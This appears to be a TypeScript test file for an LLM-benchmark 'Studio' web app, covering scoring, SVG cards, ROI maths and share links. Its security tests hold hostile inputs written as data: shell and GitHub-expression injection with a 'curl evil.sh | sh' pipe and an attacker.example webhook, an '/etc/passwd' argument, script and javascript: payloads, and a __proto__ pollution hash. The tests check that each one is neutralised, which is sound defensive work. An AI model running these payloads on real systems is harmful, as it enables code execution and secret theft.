import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';
import test from 'node:test';
import {
  buildCliCommand,
  buildGitHubActionYaml,
  buildStudioRaceCardSvg,
  computeStudioRoiHeadline,
} from '../src/lib/export';
import { computeMonthlyRoi, formatVolumeShort } from '../src/lib/roi';
import {
  buildCompletedLiveLanes,
  SHOWCASE_SCENARIO_LIST,
  SHOWCASE_SCENARIOS,
  trackShares,
} from '../src/lib/scenarios';
import {
  compareReports,
  computeParetoPoints,
  DEFAULT_WEIGHTS,
  laneSuccessful,
  sanitizeReport,
  scoreGroups,
  scoreLanes,
  stripControl,
} from '../src/lib/scoring';
import {
  buildShareUrl,
  decodeShareHash,
  encodeShareHash,
  MAX_SHARE_HASH_CHARS,
  PUBLIC_PLAYGROUND_URL,
  SHARE_HASH_PREFIX,
} from '../src/lib/share';
import { SHOWCASE_BASELINE, SHOWCASE_REPORT } from '../src/lib/showcase';
import type { RaceReport } from '../src/types';

test('stripControl removes ASCII, C1, Unicode line separators, and BiDi overrides', () => {
  const dirty = 'ok\x00\x1b[31m\x9b\u2028\u2029\u202eabc\u2066!';
  assert.equal(stripControl(dirty), 'ok[31mabc!');
});

test('sanitizeReport enforces lane cap before filtering and neutralizes type confusion', () => {
  assert.throws(
    () => sanitizeReport({ providers: Array.from({ length: 257 }, () => null) }, 256),
    /exceeds 256-lane/,
  );

  const hostile = {
    verdict: { nested: true },
    request_sha256: 123456,
    significance: { p_value: 'bad', delta_ms: null },
    providers: [
      {
        provider: { bad: 1 },
        model: ['nope'],
        mean_ttfb_ms: 120,
        p95_total_ms: 300,
        goodput_tokens_per_sec: 80,
        ci95_total_ms: [100, 'nan'],
        task_pass: ['x', 4],
      },
    ],
  };

  const clean = sanitizeReport(hostile);
  assert.equal(clean.verdict, undefined);
  assert.equal(clean.request_sha256, undefined);
  assert.equal(clean.significance, null);
  assert.equal(clean.providers[0].provider, 'unknown');
  assert.equal(clean.providers[0].model, '');
  assert.equal(clean.providers[0].ci95_total_ms, null);
  assert.equal(clean.providers[0].task_pass, null);

  // Must render SVG without throwing on sanitized hostile report
  const svg = buildStudioRaceCardSvg(clean, DEFAULT_WEIGHTS, 'tag<script>');
  assert.ok(svg.startsWith('<svg '));
  assert.ok(!svg.includes('<script>'));
  assert.ok(svg.includes('&lt;script&gt;'));
});

test('scoreLanes and scoreGroups preserve src/score.rs parity for free lanes and variant sweeps', () => {
  const local = SHOWCASE_SCENARIOS['local-apple-silicon'].report;
  const scoredLocal = scoreLanes(local.providers, {
    ttfb: 20,
    tps: 30,
    p95: 10,
    task: 20,
    cost: 0,
    cost_per_pass: 20,
  });
  assert.equal(scoredLocal.length, 4);
  assert.equal(scoredLocal[0].provider, 'mlx');
  assert.ok(scoredLocal[0].score > scoredLocal[1].score);

  const sweep: RaceReport = {
    providers: [
      { provider: 'openai', model: 'm1', variant: 'ctx-1k', mean_ttfb_ms: 100, p95_total_ms: 200, goodput_tokens_per_sec: 100 },
      { provider: 'groq', model: 'm2', variant: 'ctx-1k', mean_ttfb_ms: 80, p95_total_ms: 150, goodput_tokens_per_sec: 200 },
      { provider: 'openai', model: 'm1', variant: 'ctx-8k', mean_ttfb_ms: 300, p95_total_ms: 500, goodput_tokens_per_sec: 90 },
      { provider: 'groq', model: 'm2', variant: 'ctx-8k', mean_ttfb_ms: 200, p95_total_ms: 350, goodput_tokens_per_sec: 180 },
    ],
  };
  const groups = scoreGroups(sweep.providers, DEFAULT_WEIGHTS);
  assert.equal(groups.length, 2);
  assert.deepEqual(
    groups.map((g) => g.variant),
    ['ctx-1k', 'ctx-8k'],
  );
});

test('buildStudioRaceCardSvg scores passing lane accurately when sibling model on same provider failed', () => {
  const report: RaceReport = {
    providers: [
      { provider: 'openai', model: 'gpt-4o', successful: true, mean_ttfb_ms: 200, p95_total_ms: 400, goodput_tokens_per_sec: 120 },
      { provider: 'openai', model: 'gpt-broken', successful: false, error: 'HTTP 404' },
      { provider: 'groq', model: 'llama-3.3', successful: true, mean_ttfb_ms: 100, p95_total_ms: 250, goodput_tokens_per_sec: 260 },
    ],
  };
  const svg = buildStudioRaceCardSvg(report, DEFAULT_WEIGHTS, 'macOS');
  assert.ok(svg.includes('openai/gpt-4o'));
  assert.ok(!svg.includes('>—</text>\n<line'), 'passing lane must retain numeric score');
  // Both passing lanes must have numeric scores in the final column
  const scoreMatches = svg.match(/font-size="13" font-weight="800">[0-9]+\.[0-9]<\/text>/g) ?? [];
  assert.equal(scoreMatches.length, 2);
});

test('buildGitHubActionYaml and buildCliCommand block argument, shell, and expression injection', () => {
  const malicious: RaceReport = {
    runs: 9999999,
    providers: [
      {
        provider: 'openai',
        model: 'gpt-4o --webhook https://attacker.example $(id) ${{ secrets.OPENAI_API_KEY }}',
        p95_total_ms: 1e308,
      },
      {
        provider: '--config',
        model: '/etc/passwd',
        p95_total_ms: 400,
      },
      {
        provider: 'groq',
        model: 'llama-3.3-70b-versatile',
        p95_total_ms: 368,
      },
    ],
  };

  const yaml = buildGitHubActionYaml(malicious, 'coding; curl evil.sh | sh ${{ env.X }}');
  assert.ok(yaml.includes('providers: "groq=llama-3.3-70b-versatile"'));
  assert.ok(!yaml.includes('--webhook'));
  assert.ok(!yaml.includes('$(id)'));
  assert.ok(!yaml.includes('${{'));
  assert.ok(!yaml.includes('Infinity'));
  assert.ok(yaml.includes('--preset coding '));

  const cli = buildCliCommand(malicious, DEFAULT_WEIGHTS, 'coding');
  assert.ok(!cli.includes('-n 9999999'));
  assert.ok(!cli.includes(' --config'));
});

test('compareReports diffs same-provider model upgrades and catches regressions', () => {
  const diff = compareReports(SHOWCASE_BASELINE, SHOWCASE_REPORT, 15);
  assert.equal(diff.passed, false);
  assert.equal(diff.requestHashMatch, true);
  assert.equal(diff.regressedCount, 2);

  const upgraded = compareReports(
    {
      request_sha256: 'abc',
      providers: [
        { provider: 'openai', model: 'gpt-4o-mini', mean_ttfb_ms: 250, p95_total_ms: 500, goodput_tokens_per_sec: 100 },
      ],
    },
    {
      request_sha256: 'abc',
      providers: [
        { provider: 'openai', model: 'gpt-4.1-mini', mean_ttfb_ms: 200, p95_total_ms: 420, goodput_tokens_per_sec: 120 },
      ],
    },
    15,
  );
  assert.equal(upgraded.passed, true);
  assert.equal(upgraded.rows.length, 1);
  assert.equal(upgraded.rows[0].regressed, false);
});

test('all curated Playground scenarios sanitize, plot Pareto points, and render SVG cards', () => {
  assert.equal(SHOWCASE_SCENARIO_LIST.length, 3);
  for (const sc of SHOWCASE_SCENARIO_LIST) {
    const clean = sanitizeReport(sc.report);
    const pts = computeParetoPoints(clean.providers, 'speed');
    assert.ok(pts.length >= 4, `${sc.id} must have >= 4 speed Pareto points`);
    assert.ok(pts.some((p) => p.frontier), `${sc.id} must mark at least one Pareto frontier point`);
    const svg = buildStudioRaceCardSvg(clean, DEFAULT_WEIGHTS, sc.hardwareTag, 1_000_000);
    assert.ok(sc.hardwareTag.startsWith('Simulated example'));
    assert.ok(svg.includes('Simulated example'), `${sc.id} card must say it is simulated`);
  }
});

test('share permalinks round-trip metrics, strip private text/errors, rewrite local URLs, and reject hostile hashes', () => {
  const reportWithSecrets: RaceReport = {
    ...SHOWCASE_REPORT,
    prompt: 'TOP_SECRET_CUSTOMER_PROMPT_DO_NOT_LEAK',
    providers: [
      ...SHOWCASE_REPORT.providers.map((p) => ({
        ...p,
        prompts: [
          {
            id: 'secret-1',
            rounds: 1,
            failed_rounds: 0,
            mean_total_ms: 200,
            mean_ttfb_ms: 80,
            mean_tokens_per_sec: 120,
          },
        ],
      })),
      {
        provider: 'corp-gw',
        model: 'internal-llm',
        successful: false,
        error: 'HTTP 401: invalid key sk-secret-12345 at https://internal.corp/v1',
      },
    ],
  };

  const hash = encodeShareHash(reportWithSecrets, DEFAULT_WEIGHTS, 'Apple M4 Max · 64GB', 1_000_000);
  assert.ok(hash.startsWith(SHARE_HASH_PREFIX));
  assert.ok(hash.length < MAX_SHARE_HASH_CHARS);
  assert.ok(!hash.includes('TOP_SECRET'));
  assert.ok(!hash.includes('sk-secret'));
  assert.ok(!hash.includes('internal.corp'));

  const decoded = decodeShareHash(hash);
  assert.ok(decoded !== null);
  assert.equal(decoded.hardwareTag, 'Apple M4 Max · 64GB');
  assert.equal(decoded.monthlyVolume, 1_000_000);
  assert.equal(decoded.report.providers.length, SHOWCASE_REPORT.providers.length + 1);
  assert.equal(decoded.report.prompt, undefined);
  assert.equal(decoded.report.providers[0].prompts, undefined);
  const failedLane = decoded.report.providers[decoded.report.providers.length - 1];
  assert.equal(laneSuccessful(failedLane), false);
  assert.equal(failedLane.error, undefined);

  // Local/loopback URLs (including bracketed IPv6 [::1], 127.0.0.2, *.localhost)
  // and unsafe schemes rewrite to the public Playground; valid HTTPS strips userinfo & query.
  for (const href of [
    'http://127.0.0.1:7878/',
    'https://[::1]:8443/studio/',
    'https://127.0.0.2:8443/',
    'https://app.localhost/studio/',
    'javascript:alert(1)',
  ]) {
    const url = buildShareUrl(SHOWCASE_REPORT, DEFAULT_WEIGHTS, 'macos', 1_000_000, href);
    assert.ok(url.startsWith(`${PUBLIC_PLAYGROUND_URL}${SHARE_HASH_PREFIX}`), `href=${href} -> ${url}`);
  }
  const prodUrl = buildShareUrl(
    SHOWCASE_REPORT,
    DEFAULT_WEIGHTS,
    'macos',
    1_000_000,
    'https://u:p@example.com/studio/?tok=secret#old',
  );
  assert.ok(prodUrl.startsWith(`https://example.com/studio/${SHARE_HASH_PREFIX}`), prodUrl);
  assert.ok(!prodUrl.includes('tok=secret') && !prodUrl.includes('u:p@'));

  // Hostile crafted `#share=v1.` payload: `__proto__`, `failures`, out-of-range
  // metrics, and oversized verdict must be strictly sanitized/dropped on decode.
  const hostileRaw = JSON.stringify({
    v: 1,
    verd: 'X'.repeat(5000),
    lanes: [
      {
        provider: 'evil\ufffe\uffff',
        model: 'm1',
        mean_ttfb_ms: 1e308,
        goodput_tokens_per_sec: 120,
        failure_rate: -5,
        task_pass_rate: 99,
        cost_per_run_usd: -10,
        error: 'leaked-error',
        failures: [1, 2, 3],
        prompts: [{ id: 'p1' }],
      },
    ],
  }).replace('"provider":', '"__proto__":{"polluted":true},"provider":');
  const hostileB64 = Buffer.from(hostileRaw, 'utf8').toString('base64url');
  const hostileDecoded = decodeShareHash(`${SHARE_HASH_PREFIX}${hostileB64}`);
  assert.ok(hostileDecoded !== null);
  assert.equal(({} as Record<string, unknown>).polluted, undefined);
  assert.equal(hostileDecoded.report.verdict?.length, 320);
  const hl = hostileDecoded.report.providers[0] as unknown as Record<string, unknown>;
  assert.equal(Object.prototype.hasOwnProperty.call(hl, '__proto__'), false);
  assert.equal(hl.failures, undefined);
  assert.equal(hl.prompts, undefined);
  assert.equal(hl.error, undefined);
  assert.equal(hl.mean_ttfb_ms, undefined);
  assert.equal(hl.failure_rate, undefined);
  assert.equal(hl.task_pass_rate, undefined);
  assert.equal(hl.cost_per_run_usd, undefined);
  assert.equal(hl.provider, 'evil');

  // Fail-closed decoding on malformed, oversized, or wrong-version hashes.
  assert.equal(decodeShareHash('#scenario=coding'), null);
  assert.equal(decodeShareHash(`${SHARE_HASH_PREFIX}!!!not-b64!!!`), null);
  assert.equal(decodeShareHash(`${SHARE_HASH_PREFIX}${'A'.repeat(MAX_SHARE_HASH_CHARS + 10)}`), null);
  const badVer = `${SHARE_HASH_PREFIX}${btoa(JSON.stringify({ v: 2, lanes: [] })).replace(/=+$/, '')}`;
  assert.equal(decodeShareHash(badVer), null);
});

test('Studio ROI module & SVG card banner match Rust quality, concurrency, open-loop, and rounding parity', () => {
  assert.equal(formatVolumeShort(999_950), '1M');
  assert.equal(formatVolumeShort(999_950_000), '1B');

  const headline = computeStudioRoiHeadline(SHOWCASE_REPORT, 1_000_000);
  assert.ok(headline && headline.includes('ROI at 1M req/mo:'), `got ${headline}`);
  assert.ok(headline && headline.includes(' vs ') && headline.includes('/mo)'), `got ${headline}`);
  const svg = buildStudioRaceCardSvg(SHOWCASE_REPORT, DEFAULT_WEIGHTS, 'us-east-1\ufffe', 1_000_000);
  assert.ok(svg.includes('ROI at 1M req/mo:'), 'ROI callout must render in Studio SVG card');
  assert.ok(!svg.includes('\ufffe'), 'XML 1.0 illegal noncharacters must be stripped');

  // Positive control: two valid passing lanes emit a real savings headline.
  const twoValid: RaceReport = {
    providers: [
      { provider: 'a', model: 'm1', mean_ttfb_ms: 80, goodput_tokens_per_sec: 120, cost_per_run_usd: 0.001, task_pass_rate: 1 },
      { provider: 'b', model: 'm2', mean_ttfb_ms: 120, goodput_tokens_per_sec: 100, cost_per_run_usd: 0.01, task_pass_rate: 1 },
    ],
  };
  assert.ok(computeStudioRoiHeadline(twoValid, 1_000_000)?.includes('saves '));

  // All 0%-pass lanes (with valid mean_ttfb_ms so laneSuccessful is true) must suppress savings.
  const allBroken: RaceReport = {
    providers: [
      { provider: 'a', model: 'm1', mean_ttfb_ms: 80, goodput_tokens_per_sec: 120, cost_per_run_usd: 0.001, task_pass_rate: 0 },
      { provider: 'b', model: 'm2', mean_ttfb_ms: 120, goodput_tokens_per_sec: 100, cost_per_run_usd: 0.01, task_pass_rate: 0 },
    ],
  };
  assert.equal(computeStudioRoiHeadline(allBroken, 1_000_000), null);

  // Mixed `--sweep` variants (with valid mean_ttfb_ms) must suppress cross-variant savings.
  const mixedVariants: RaceReport = {
    providers: [
      { provider: 'openai', model: 'm', variant: 'short', mean_ttfb_ms: 80, goodput_tokens_per_sec: 120, cost_per_run_usd: 0.001 },
      { provider: 'openai', model: 'm', variant: 'long', mean_ttfb_ms: 120, goodput_tokens_per_sec: 100, cost_per_run_usd: 0.01 },
    ],
  };
  assert.equal(computeStudioRoiHeadline(mixedVariants, 1_000_000), null);

  // Open-loop `--rps` reports divide cost_per_run_usd by successful requests per round.
  const openLoop: RaceReport = {
    providers: [
      {
        provider: 'p',
        model: 'm',
        concurrency: 1,
        measured_rounds: 2,
        measured_requests: 20,
        failed_requests: 0,
        mean_ttfb_ms: 80,
        goodput_tokens_per_sec: 100,
        cost_per_run_usd: 0.01,
      },
    ],
  };
  const olRoi = computeMonthlyRoi(openLoop, 1_000_000);
  assert.ok(olRoi !== null);
  assert.ok(Math.abs(olRoi.cheapest.monthlyUsd - 1_000) < 1e-6, `got ${olRoi.cheapest.monthlyUsd}`);
});

test('trackShares keeps the real TTFT share and scales finished lanes to the slowest one', () => {
  const lane = {
    provider: 'p', model: 'm', tokens: 10, elapsed_ms: 500, ttfb_ms: 450, server_ms: null,
    live_tps: 100, rounds_done: 4, expected_rounds: 4, finished: true, error: null,
    ratelimit: null, preview: '',
  };
  // 90% of the time went to the first token: no cap hides it.
  assert.deepEqual(trackShares(lane, 1000), { ttfb: 45, gen: 5 });
  assert.deepEqual(trackShares({ ...lane, elapsed_ms: 1000, ttfb_ms: 200 }, 1000), { ttfb: 20, gen: 80 });
  // Other lanes still running: a finished lane fills its track.
  assert.deepEqual(trackShares(lane, null), { ttfb: 90, gen: 10 });
  // A streaming lane shows progress, and bad input never leaves 0..100.
  const live = trackShares({ ...lane, finished: false, rounds_done: 1 }, null);
  assert.ok(live.ttfb + live.gen > 0 && live.ttfb + live.gen <= 96);
  const bad = trackShares({ ...lane, elapsed_ms: Number.NaN, ttfb_ms: 9e9 }, Number.NaN);
  assert.ok(bad.ttfb === 0 && bad.gen === 100);
});

test('buildCompletedLiveLanes materializes timing telemetry and aggregator SVG labels avoid prefix truncation', () => {
  const lanes = buildCompletedLiveLanes(SHOWCASE_REPORT);
  assert.equal(lanes.length, SHOWCASE_REPORT.providers.length);
  for (const lane of lanes) {
    assert.equal(lane.finished, true);
    assert.ok(lane.live_tps > 0);
    assert.ok((lane.tps_history?.length ?? 0) === 16);
  }

  // Shared snapshots can suppress synthetic sparklines and hostile numeric strings must never yield NaN.
  const noSpark = buildCompletedLiveLanes(SHOWCASE_REPORT, { includeSparklines: false });
  assert.equal(noSpark[0].tps_history?.length, 0);
  const hostile = sanitizeReport({
    providers: [
      { provider: 'bad', model: 'm', mean_ttfb_ms: 'oops', mean_total_ms: Number.NaN, goodput_tokens_per_sec: Infinity },
    ],
  });
  const safeLanes = buildCompletedLiveLanes(hostile);
  assert.equal(safeLanes[0].finished, false);
  assert.equal(Number.isNaN(safeLanes[0].tokens), false);
  assert.equal(Number.isNaN(safeLanes[0].elapsed_ms), false);
  assert.equal(safeLanes[0].ttfb_ms, null);

  const aggReport: RaceReport = {
    significance: {
      a: 'openrouter/anthropic/claude-haiku-4.5',
      b: 'openrouter/meta-llama/llama-3.3-70b-instruct',
      delta_ms: 302,
      p_value: 0.003,
      significant: true,
    },
    providers: [
      { provider: 'openrouter', model: 'anthropic/claude-haiku-4.5', variant: 'ctx-4k', mean_ttfb_ms: 220, p95_total_ms: 480, goodput_tokens_per_sec: 150 },
      { provider: 'openrouter', model: 'meta-llama/llama-3.3-70b', variant: 'ctx-4k', mean_ttfb_ms: 190, p95_total_ms: 520, goodput_tokens_per_sec: 95 },
    ],
  };
  const svg = buildStudioRaceCardSvg(aggReport, DEFAULT_WEIGHTS, 'us-east-1');
  assert.ok(svg.includes('#1 claude-haiku-4.5 [ctx-4k]'));
  assert.ok(svg.includes('openrouter · anthropic'));
  assert.ok(svg.includes('claude-haiku-4.5 vs llama-3.3-70b-instruct'));
  assert.ok(svg.includes('p = 0.003'), 'shortened verdict must preserve p-value');
});

test('docs/site/data/leaderboard.json lists only measured runs with valid share links', () => {
  const lbPath = path.resolve(process.cwd(), '../docs/site/data/leaderboard.json');
  const lb = JSON.parse(fs.readFileSync(lbPath, 'utf8')) as {
    benchmarks: Array<{
      id: string;
      provenance: string;
      studio_href: string;
      lanes: unknown[];
    }>;
  };
  for (const bench of lb.benchmarks) {
    assert.equal(bench.provenance, 'measured', `${bench.id} is not a real run`);
    if (bench.studio_href.includes('#share=v1.')) {
      const hash = bench.studio_href.slice(bench.studio_href.indexOf('#'));
      const decoded = decodeShareHash(hash);
      assert.ok(decoded !== null && decoded.report.providers.length === bench.lanes.length);
    }
  }
});
